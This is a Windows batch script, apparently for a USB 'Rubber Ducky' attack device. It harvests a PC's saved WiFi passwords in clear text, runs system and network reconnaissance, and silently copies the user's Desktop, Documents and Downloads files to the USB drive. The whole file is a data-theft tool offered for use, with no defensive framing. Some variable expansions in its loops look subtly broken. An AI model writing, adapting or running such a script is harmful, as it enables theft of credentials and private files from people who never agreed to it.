@echo off
title Rubber Ducky Data Collector
cls

echo.
echo 🦆 Rubber Ducky PC Data Collector
echo 📦 Collecting ALL data to USB...
echo.

set "USB_DRIVE=%~d0"
set "DATA_FOLDER=%USB_DRIVE%PC_Data_Dump"

echo 📁 Creating data folder: %DATA_FOLDER%
if not exist "%DATA_FOLDER%" mkdir "%DATA_FOLDER%"
if not exist "%DATA_FOLDER%\Command_Outputs" mkdir "%DATA_FOLDER%\Command_Outputs"
if not exist "%DATA_FOLDER%\Copied_Files" mkdir "%DATA_FOLDER%\Copied_Files"

echo 📶 Extracting WiFi passwords...
netsh wlan show profiles > "%DATA_FOLDER%\wifi_profiles.txt"

for /f "tokens=2 delims=:" %%i in ('netsh wlan show profiles ^| findstr "All User Profile"') do (
    set "profile=%%i"
    set "profile=!profile:~1!"
    echo Extracting: !profile!
    netsh wlan show profile name="!profile!" key=clear >> "%DATA_FOLDER%\wifi_passwords.txt" 2>nul
)

echo ⚡ Running system reconnaissance commands...
systeminfo > "%DATA_FOLDER%\Command_Outputs\systeminfo.txt"
ipconfig /all > "%DATA_FOLDER%\Command_Outputs\ipconfig.txt"
arp -a > "%DATA_FOLDER%\Command_Outputs\arp_table.txt"
netstat -ano > "%DATA_FOLDER%\Command_Outputs\netstat.txt"
net user > "%DATA_FOLDER%\Command_Outputs\net_user.txt"
tasklist > "%DATA_FOLDER%\Command_Outputs\tasklist.txt"
dir %SystemDrive%\Users > "%DATA_FOLDER%\Command_Outputs\users_list.txt"

echo 📂 Copying files from user directories...
set "USERDIR=%USERPROFILE%"
xcopy "%USERDIR%\Desktop\*.*" "%DATA_FOLDER%\Copied_Files\" /S /I /Y >nul 2>&1
xcopy "%USERDIR%\Documents\*.*" "%DATA_FOLDER%\Copied_Files\" /S /I /Y >nul 2>&1
xcopy "%USERDIR%\Downloads\*.*" "%DATA_FOLDER%\Copied_Files\" /S /I /Y >nul 2>&1

echo 📊 Creating summary...
echo =============================== > "%DATA_FOLDER%\summary.txt"
echo RUBBER DUCKY DATA COLLECTION >> "%DATA_FOLDER%\summary.txt"
echo =============================== >> "%DATA_FOLDER%\summary.txt"
echo. >> "%DATA_FOLDER%\summary.txt"
echo Collection Time: %date% %time% >> "%DATA_FOLDER%\summary.txt"
echo Computer: %COMPUTERNAME% >> "%DATA_FOLDER%\summary.txt"
echo User: %USERNAME% >> "%DATA_FOLDER%\summary.txt"
echo. >> "%DATA_FOLDER%\summary.txt"

dir "%DATA_FOLDER%\Copied_Files" /b >nul
set /a filecount=0
for /f %%a in ('dir "%DATA_FOLDER%\Copied_Files" /b ^| find /c /v ""') do set /a filecount=%%a
echo Files Copied: !filecount! >> "%DATA_FOLDER%\summary.txt"

echo WiFi Profiles: >> "%DATA_FOLDER%\summary.txt"
find /c "All User Profile" "%DATA_FOLDER%\wifi_profiles.txt" >> "%DATA_FOLDER%\summary.txt"

echo. >> "%DATA_FOLDER%\summary.txt"
echo Data Location: %DATA_FOLDER% >> "%DATA_FOLDER%\summary.txt"

echo.
echo ✅ COLLECTION COMPLETE!
echo 📍 Data saved to: %DATA_FOLDER%
echo.
echo 📋 Collected Data:
dir "%DATA_FOLDER%" /b

echo.
pause